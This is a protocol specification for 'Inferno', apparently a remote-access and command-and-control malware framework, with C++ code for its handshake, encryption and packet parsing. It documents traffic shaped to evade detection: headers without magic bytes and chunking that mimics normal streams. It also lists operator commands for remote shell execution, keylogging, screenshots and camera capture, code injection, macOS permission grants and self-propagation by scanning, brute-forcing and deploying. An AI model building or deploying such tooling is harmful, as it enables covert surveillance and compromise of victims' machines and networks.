# Communication Protocol

## 1. Overview

Inferno uses a custom binary protocol over TCP or HTTP/2. Two framing formats exist:

- **Legacy format**: Fixed `0xDEADBEEF` magic, big-endian fields — used for fallback/backward compatibility
- **Malleable format**: XOR-masked header with variant scattering, no fixed magic bytes — used for all new connections after a session key exchange

Both formats encrypt payloads with **AES-256-GCM** (12-byte random IV, 16-byte GCM tag). The opcode is authenticated as AAD.

---

## 2. Wire Formats

### 2.1 Legacy Format

```
┌──────────────────────────────────────────────┐
│  magic: 4 bytes (0xDEADBEEF, big-endian)    │
├──────────────────────────────────────────────┤
│  opcode: 2 bytes (big-endian)                │
├──────────────────────────────────────────────┤
│  payload_size: 4 bytes (big-endian)          │
├──────────────────────────────────────────────┤
│  payload: variable (encrypted with AES-GCM)  │
│    [12-byte IV][ciphertext][16-byte tag]     │
└──────────────────────────────────────────────┘
```

Legacy `PacketHeader`:

```cpp
#pragma pack(push, 1)
struct PacketHeader {
    uint32_t magic;         // 0xDEADBEEF
    uint16_t opcode;
    uint32_t payload_size;
};
#pragma pack(pop)
```

### 2.2 Malleable Format

```
┌──────────────────────────────────────────────┐
│  header: 10 bytes (XOR-masked)               │
│    opcode (2 bytes) + payload_size (4 bytes) │
│    scattered by variant, 4 reserved bytes    │
│    XOR'd with HMAC-SHA256(session_key, cnt)  │
├──────────────────────────────────────────────┤
│  payload: variable (encrypted with AES-GCM)  │
│    [12-byte IV][ciphertext][16-byte tag]     │
└──────────────────────────────────────────────┘
```

The 10-byte header has **no magic bytes**. The 6 meaningful bytes (opcode + size) are placed in one of 3 variant layouts, with the remaining 4 bytes zeroed (reserved). The entire header is XOR-masked with the first 10 bytes of `HMAC-SHA256(session_key, packet_counter)`.

### 2.3 Malleable Variant Layouts

Three possible field-to-position mappings, selected by `mask[0] % 3`:

| Field ID | Meaning |
|---|---|
| `0` | Reserved (zero) |
| `1` | Opcode byte 0 (high) |
| `2` | Opcode byte 1 (low) |
| `3` | Size byte 0 (high) |
| `4` | Size byte 1 |
| `5` | Size byte 2 |
| `6` | Size byte 3 (low) |

| Variant | Position mappings |
|---|---|
| `VAR_0` | `[size(4)] [opcode(2)] [reserved(4)]` |
| `VAR_1` | `[opcode(2)] [reserved(2)] [size_hi(2)] [size_lo(2)]` |
| `VAR_2` | `[res(1)] [size_hi(2)] [opcode(2)] [size_lo(2)] [res(3)]` |

Deserialization tries all three variants with the derived mask; the correct one is identified by successful GCM authentication tag validation on the decrypted payload.

---

## 3. Session Key Exchange

### 3.1 TCP Handshake

```
Agent                    Server
  |                        |
  |── TCP connect ────────→|
  |                        |  RAND_bytes(greeting[64])
  |←── greeting (64 raw) ──|
  |                        |
  | derive session_key ←───┤── derive session_key
  |     = HMAC-SHA256(     |     = HMAC-SHA256(
  |       handshake_secret,|       handshake_secret,
  |       greeting)[:16]   |       greeting)[:16]
  |                        |
  |←── SYS_REQ_INFO ───────|
  |                        |
  |── SYS_RES_INFO ───────→|
```

Parameters:
- **Greeting**: 64 random bytes from `RAND_bytes()`
- **Handshake secret**: 32-byte compiled-in constant
- **Session key**: First 16 bytes of `HMAC-SHA256(handshake_secret, greeting)`
- **Send/recv counters**: Start at 0, incremented per-packet per-direction

The `C2Transport` wrapper handles this exchange transparently:

```cpp
bool C2Transport::performGreetingExchange() {
    // For TCP: server sends greeting first
    uint8_t greeting[CryptoContext::GREETING_SIZE];
    int n = m_transport->recv(greeting, sizeof(greeting));  // 64 bytes
    if (n != sizeof(greeting)) return false;

    auto key = CryptoContext::deriveSessionKey(greeting);
    setSessionKey(key.data(), key.size());
    return true;
}
```

### 3.2 HTTP/2 Handshake

For HTTP/2, the agent sends a 1-byte magic (`0x00`) first to trigger the server's greeting response. The handshake is otherwise identical.

---

## 4. Encryption

### AES-256-GCM Parameters

| Parameter | Value |
|---|---|
| Cipher | AES-256-GCM |
| Key | 32 bytes (from `CryptoContext::init()`) |
| IV | 12 random bytes per packet |
| Tag | 16 bytes |
| AAD | Opcode (2 bytes, big-endian) |
| Overhead | 28 bytes (12 IV + 16 tag) per payload |

### Wire Encryption Format

```
encrypted_payload = IV[12] || AES-GCM-encrypt(plaintext, key, IV, AAD=opcode) || tag[16]
```

### Default AES Key (for non-malleable mode)

When the legacy format is used without a session key (e.g., in tests), a compiled-in static key is used:

```cpp
static const uint8_t DEFAULT_KEY[32] = {
    0x0F, 0x1E, 0x2D, 0x3C, 0x4B, 0x5A, 0x69, 0x78,
    0x87, 0x96, 0xA5, 0xB4, 0xC3, 0xD2, 0xE1, 0xF0,
    0x01, 0x23, 0x45, 0x67, 0x89, 0xAB, 0xCD, 0xEF,
    0xFE, 0xDC, 0xBA, 0x98, 0x76, 0x54, 0x32, 0x10
};
```

### Maximum Payload Size

```cpp
static constexpr size_t MAX_PLAINTEXT_SIZE = 10 * 1024 * 1024;  // 10 MiB
static constexpr size_t MAX_WIRE_SIZE = MAX_PLAINTEXT_SIZE + 28; // 10 MiB + GCM overhead
```

Any packet with `payload_size > MAX_WIRE_SIZE` is rejected during deserialization.

---

## 5. Opcodes

### System & Control

| Code | Name | Direction | Payload |
|---|---|---|---|
| `0x0000` | `PING` | Server → Agent | Empty |
| `0x0001` | `PONG` | Agent → Server | Empty, or piggybacked keystrokes |
| `0x0002` | `SYS_REQ_INFO` | Server → Agent | Empty |
| `0x0003` | `SYS_RES_INFO` | Agent → Server | `"ID: <uuid> \| Host: <host> \| User: <user> \| OS: <os>"` |
| `0x0004` | `CMD_EXEC` | Server → Agent | `[len:2][command:len]` |
| `0x0005` | `CMD_RES` | Agent → Server | `[status:1][len:2][chunk:len]` |
| `0x0006` | `PROC_LIST_REQ` | Server → Agent | Empty |
| `0x0007` | `PROC_LIST_RES` | Agent → Server | Paged process entries |

### Surveillance

| Code | Name | Direction | Payload |
|---|---|---|---|
| `0x0100` | `KEYLOG_START` | Server → Agent | Empty |
| `0x0101` | `KEYLOG_STOP` | Server → Agent | Empty |
| `0x0102` | `KEYLOG_DUMP` | Server → Agent | Empty |
| `0x0103` | `STREAM_FILE` | Reserved | Reserved |
| `0x0104` | `STREAM_CAMERA` | Reserved | Reserved |
| `0x0105` | `STREAM_DESKTOP` | Reserved | Reserved |
| `0x0106` | `PROPAGATE` | Server → Agent | `[cmd:1][target:N]` |
| `0x0107` | `PROPAGATE_RES` | Agent → Server | `[success:1][out_len:2][output:out_len]` |
| `0x0108` | `KEYLOG_DATA` | Agent → Server | Keystroke buffer (alternative path, not actively used) |
| `0x0109` | `SCAN_RESULT` | Agent → Server | Scan report from EntitlementScanner |
| `0x010A` | `INJECT` | Server → Agent | Target path string |
| `0x010B` | `INJECT_RES` | Agent → Server | `"<path>\|<bundle>\|<capability>\|<success>"` |
| `0x010C` | `SCREENSHOT_REQ` | Server → Agent | `[subtype:1]` (0/1=screenshot, 2=camera) |
| `0x010D` | `SCREENSHOT_RES` | Agent → Server | `[status:2][w:4][h:4][jpeg_size:4][jpeg:jpeg_size]` |
| `0x010E` | `TCC_GRANT` | Server → Agent | Bundle ID string |
| `0x010F` | `TCC_GRANT_RES` | Agent → Server | `"<bundle_id>\|<success>"` |

---

## 6. Payload Formats

### 6.1 CMD_EXEC (0x0004) — Shell Command

```
Offset  Size  Description
0       2     Command length (big-endian uint16)
2       N     Command string (no null terminator)
```

### 6.2 CMD_RES (0x0005) — Chunked Output

```
Offset  Size  Description
0       1     Status: 0=data, 1=last, 2=error
1       2     Chunk length (big-endian uint16)
3       N     Output chunk
```

Chunks are 4096 bytes max, with randomized inter-chunk delay (50-250ms). The 4096-byte page size matches libc buffers, SSH, and HTTPS — indistinguishable from normal streaming traffic.

### 6.3 PROC_LIST_RES (0x0007) — Paged Process List

```
Offset  Size  Description
0       2     Page index (0-based, big-endian uint16)
2       1     Is last page (1=yes, 0=no)
3       2     Entries in this page (big-endian uint16)
5       -     Sequence of process entries

Process entry:
  0       4     PID (big-endian uint32)
  4       2     Name length (big-endian uint16)
  6       N     Name (no null terminator)
```

### 6.4 PROPAGATE (0x0106)

```
Offset  Size  Description
0       1     Command: 0=SCAN, 1=BRUTE, 2=DEPLOY
1       N     Target (hostname or IP string)
```

### 6.5 SCREENSHOT_RES (0x010D)

```
Offset  Size  Description
0       2     Status (0=success, 1=failure)
2       4     Width (big-endian uint32)
6       4     Height (big-endian uint32)
10      4     JPEG data size (big-endian uint32)
14      N     JPEG bytes
```

---

## 7. Serialization Conventions

- **Integer endianness**: All multi-byte integers are serialized using **explicit bit-shifting**, not casting or `htonl`. This ensures portability across architectures:

```cpp
void append_u16(std::vector<uint8_t>& out, uint16_t value) {
    out.push_back((value >> 8) & 0xFF);   // high byte
    out.push_back(value & 0xFF);           // low byte
}

uint16_t read_u16(const uint8_t* data) {
    return (static_cast<uint16_t>(data[0]) << 8) | data[1];
}
```

- **Strings**: No null terminator — length is always carried separately
- **PacketHeader**: The `magic`, `opcode`, and `payload_size` are read byte-by-byte (big-endian). No packed struct cast is used, even for legacy format
- **Malleable deserialization**: Tries all 3 variants, confirms correct variant via GCM auth tag validation

---

## 8. Deserialization Algorithm

```cpp
std::optional<Packet> Packet::deserialize(
    const std::vector<uint8_t>& raw_data,
    const uint8_t* session_key,     // null → legacy mode
    uint64_t packet_counter)         // used for mask derivation
{
    if (raw_data.size() < 10) return std::nullopt;

    if (session_key != nullptr) {
        // Malleable mode
        auto mask = CryptoContext::hmacSha256(session_key, 32,
                      reinterpret_cast<const uint8_t*>(&packet_counter), 8);

        for (int variant = 0; variant < 3; variant++) {
            // Unmask header with mask[:10]
            uint8_t unmasked[10];
            for (int i = 0; i < 10; i++) unmasked[i] = raw_data[i] ^ mask[i];

            // Extract opcode + size using variant layout
            uint16_t cand_opcode = ...;
            uint32_t cand_size = ...;

            if (cand_size > MAX_WIRE_SIZE) continue;
            if (raw_data.size() < 10 + cand_size) continue;

            // Try GCM decrypt with AAD = opcode
            auto decrypted = CryptoContext::instance().decrypt(
                encrypted_payload, {cand_opcode_be, 2});
            if (decrypted) return Packet{...};
        }
        return std::nullopt;
    }

    // Legacy mode (session_key == null)
    // Read magic, opcode, size as big-endian bytes
    uint32_t magic = ...;
    if (magic != 0xDEADBEEF) return std::nullopt;
    // ... decrypt and return
}
```

---

## 9. Transport Comparison

| Feature | TCP | HTTP/2 |
|---|---|---|
| Session key exchange | Server sends 64-byte greeting | Agent sends init byte, server responds |
| Stream initiation | Bidirectional | Client-initiated only |
| Server → Agent commands | Immediate send | Enqueued, flushed on next client stream |
| TLS | No (plain TCP) | Yes (TLS via nghttp2) |
| Packet framing | Malleable 10-byte header | nghttp2 DATA frames |
| Heartbeat | PING/PONG via opcodes | PING/PONG via opcodes (no server push) |
